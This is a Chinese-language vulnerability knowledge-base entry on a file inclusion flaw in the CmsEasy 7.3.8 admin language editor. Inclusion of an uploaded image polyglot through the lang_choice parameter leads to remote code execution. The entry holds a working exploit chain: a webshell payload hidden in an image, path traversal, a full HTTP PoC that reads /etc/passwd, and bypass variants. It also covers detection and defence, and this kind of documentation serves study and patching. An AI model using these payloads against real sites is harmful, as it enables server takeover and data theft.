---
id: web-php-file-inclusion-cmseasy-language-edit-lang-choice-upload-image-rce
title: CmsEasy 后台语言编辑 edit_action：GET lang_choice 拼入 include 路径，包含上传的图片马实现 RCE
type: scenario
domain: web
path: web/php/file-inclusion
technique: cmseasy-language-edit-lang-choice-include-upload-image
tags:
- php
- cmseasy
- cms
- file-inclusion
- lfi
- image-upload
- polyglot
- rce
- admin
cve: []
severity: high
confidence: high
affected_versions: CmsEasy 7.3.8
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1215
  verified_at: '2026-12-14T04:57:30+08:00'
  notes: 已对照原文全文与 19 张图核对：图15 lang_choice 取 GET 并拼入 path；图17 第299行 include 与 submit 分支；图18 上传头像落地路径；图19 lang_choice 指向上传图片并携带命令参数返回 passwd 内容。affected_versions=CmsEasy 7.3.8 由原文明确。dedup 无候选（worker 已存 raw），人工比对无同链。未执行 PoC。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-cmseasy-language-edit-lang-choice-upload-image-rce/
draft: false
kb_aliases:
- CmsEasy 文件包含
- language edit lang_choice
- 图片马上传包含
- CmsEasy 7.3.8 RCE
- include($path) 语言编辑
- lang_choice 路径穿越
---

## 一句话结论

CmsEasy 7.3.8 后台语言编辑 `lib/admin/language_admin.php` 的 `edit_action` 把 GET 参数 `lang_choice` 直接拼到 `$path = ROOT.'/lang/'.$langurlname.'/'.$lang_choice`，并在第 299 行 `include($path)`；请求不传 `submit` 参数即可跳过前面的写文件分支直达 include。攻击者先把 PHP 代码藏在上传的图片文件中（任意用户可用的图片/头像上传，扩展名合法），再令 `lang_choice=../../html/upload/images/<日期>/<文件>.png&a=cat /etc/passwd`，include 按文件内容解析 PHP 标签，图片中的 `system($_GET['a'])` 被执行，形成后台文件包含到 RCE 的完整链。

## 原理

- **路径拼接**：`edit_action()` 先取 `$lang_choice`（默认 `system.php`，存在 `$_GET['lang_choice']` 时整体覆盖）、`$langid=front::get('id')`，用 id 查语言包得到 `$langurlname`，然后 `$path=ROOT.'/lang/'.$langurlname.'/'.$lang_choice;`。`lang_choice` 位于路径最末且完全可控，`../../` 可以把 `lang/<langurlname>/` 弹掉，指向 Web 根下的任意路径。
- **include sink**：函数中 `if (front::post('submit')) { ...file_get_contents/file_put_contents/FTP 上传... }` 之后，第 299 行无条件执行 `$content = include($path);`。因此只要不提交 `submit` 参数，就不会进入写文件分支，直接走到 include；`lang_choice` 的取值即被包含的文件。
- **为什么图片能执行**：PHP 的 `include` 只按文件内容查找 `<?php ?>` 标签，不关心扩展名与 Content-Type。CmsEasy 的图片/头像上传默认禁止 `.php` 后缀，但允许 `.png` 等图片后缀，攻击者上传「PNG 头/图片内容 + `<?php system($_GET['a']);?>`」的图片马即可同时满足上传校验与代码执行。
- **上传来源**：原文指出系统对任意用户都提供文件/图片上传功能（示例为会员中心头像上传，落地路径 `/html/upload/images/202001/15791876020373.png`）；上传者与触发 LFI 的后台语言编辑接口可以不是同一权限层级，降低利用门槛。
- **实测证据**：请求 `POST /index.php?case=language&act=edit&admin_dir=admin&site=default&id=1&lang_choice=../../html/upload/images/202001/15791876020373.png&a=cat /etc/passwd`（body 为空，无 `submit`）返回 200，响应体为 `/etc/passwd` 内容，证明图片马被 include 且命令执行成功。
- **版本说明**：原文审计版本为 CmsEasy 7.3.8（2019-12-30），作者称问题已上报并在后续版本修复。

## 触发条件

- 拥有可访问后台语言编辑接口（`case=language&act=edit`）的管理员会话。
- 系统中存在可上传任意内容图片的功能（任意注册用户或管理员），上传目录可被 Web 访问且未被禁止 include。
- 知道上传文件的相对路径（返回 URL 中可见，形如 `/html/upload/images/YYYYMM/<name>.png`）。
- `lang_choice` 未做路径白名单/`realpath` 校验（原文环境 CmsEasy 7.3.8）；`open_basedir` 未限制跨目录包含。

## 利用步骤

1. 制作图片马：在合法图片内容（PNG/GIF/JPEG 头）后追加 `<?php system($_GET['a']);?>`，保持图片扩展名。
2. 通过会员中心头像或图片上传功能上传该文件，记录返回路径（如 `/html/upload/images/202001/15791876020373.png`）。
3. 登录/保持后台会话，抓取语言编辑请求：`POST /index.php?case=language&act=edit&admin_dir=admin&site=default&id=1`。
4. 关键：请求中不要带 `submit` 参数，在 URL 上追加 `lang_choice=../../html/upload/images/202001/15791876020373.png&a=<命令>`；`../../` 把 `ROOT/lang/<langurlname>/` 弹到 Web 根，命中上传目录。
5. 发送请求，响应体即命令输出（原文用 `a=cat /etc/passwd` 验证）；把 `a` 换成任意命令即可执行，也可改用一句话 `<?php @eval($_POST[x]);?>` 维持交互。
6. 按上传目录实际深度调整 `../` 层数；若 `langurlname` 为空或不同，先通过 `id` 枚举确认。

## PoC

```http
# 前置：上传图片马（会员头像/图片上传），落地 /html/upload/images/202001/15791876020373.png
# 图片内容示例：<PNG 头/图片字节><?php system($_GET['a']);?>

# 触发：不传 submit，lang_choice 穿越到上传目录，a 为任意命令
POST /index.php?case=language&act=edit&admin_dir=admin&site=default&id=1&lang_choice=../../html/upload/images/202001/15791876020373.png&a=cat%20/etc/passwd HTTP/1.1
Host: target
Cookie: PHPSESSID=<后台会话>; login_username=admin; login_password=<登录校验值>
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

# 响应 200，响应体为 /etc/passwd 内容（root:x:0:0:...）
```

关键服务端逻辑（原文恢复）：

```php
function edit_action() {
    $lang_choice = 'system.php';
    if (isset($_GET['lang_choice'])) {
        $lang_choice = $_GET['lang_choice'];
    }
    $langid = front::get('id');
    $lang = new lang();
    $langdata = $lang->getrows('id='.$langid, 1);
    if (is_array($langdata)) {
        $langurlname = $langdata[0]['langurlname'];
    }
    $path = ROOT.'/lang/'.$langurlname.'/'.$lang_choice;
    if (front::post('submit')) {
        $content = file_get_contents($path);
        // ... 编辑/写回/FTP 上传 ...
    }
    // 第 299 行：不传 submit 时直达此处
    $content = include($path);
}
```

## 变体与关联

- **同族「上传图片 + 包含」链**：[[web-php-file-inclusion-language-pref-path-traversal-image-polyglot-rce]]（另一 CMS 的语言设置 cont1 写配置路径 + 图片马包含，结构类似但写入点/包含点不同）；[[web-php-file-inclusion-upload-jpg-script-tag-lfi]]（通用上传图片 + LFI 执行 PHP）。
- **同产品关联**：[[web-php-rce-cmseasy-language-admin-add-action-array-injection]]（同一语言包控制器 add_action 的数组语法注入写 PHP）；[[web-php-rce-cmseasy-cve-2021-42643-template-save-file-write]]（模板保存写 shell，可替代图片马作为「可控内容」来源）。
- **变体**：图片马可换 `GIF89a` 头、短标签、`<?=`；上传点若二次渲染，需把 PHP 代码放在不被重编码的尾部或改用日志/ session 文件包含；`lang_choice` 可尝试 URL 编码、`....//`、绝对路径；也可直接包含服务器上已有的含 PHP 代码文件（日志、临时文件）。
- **边界**：需要后台语言编辑权限；上传目录需可被 Web 访问；`open_basedir` 可能限制 include 跨目录；若上传接口对图片做了严格内容解析，图片马需专门构造。

## 检测与防御

- **代码层**：`lang_choice` 只允许白名单语言文件名（如 `^[a-z0-9_]+\.php$`），拼接后 `realpath` 校验必须位于 `ROOT/lang/<langurlname>/` 内；include 路径不要取用户输入；上传图片做魔数校验与二次渲染，禁止 PHP 标签。
- **配置层**：上传目录禁止 PHP 解析（Nginx `location ~* /upload/.*\.(php|phtml)$ { deny all; }` 或独立无解析的存储域）；`open_basedir` 限制包含范围；后台强口令/MFA。
- **检测**：后台请求 `case=language&act=edit` 的 `lang_choice` 含 `../`、`%2e%2e`、指向 `upload` 目录；响应体出现 `/etc/passwd`、命令输出或异常二进制内容；上传目录出现内含 `<?php`、`eval`、`system`、`$_GET` 的图片文件；include 日志中出现非语言目录路径。
- **防御**：升级到厂商修复版本；WAF 拦截 `lang_choice` 路径穿越；对上传文件与语言文件做完整性/内容审计。
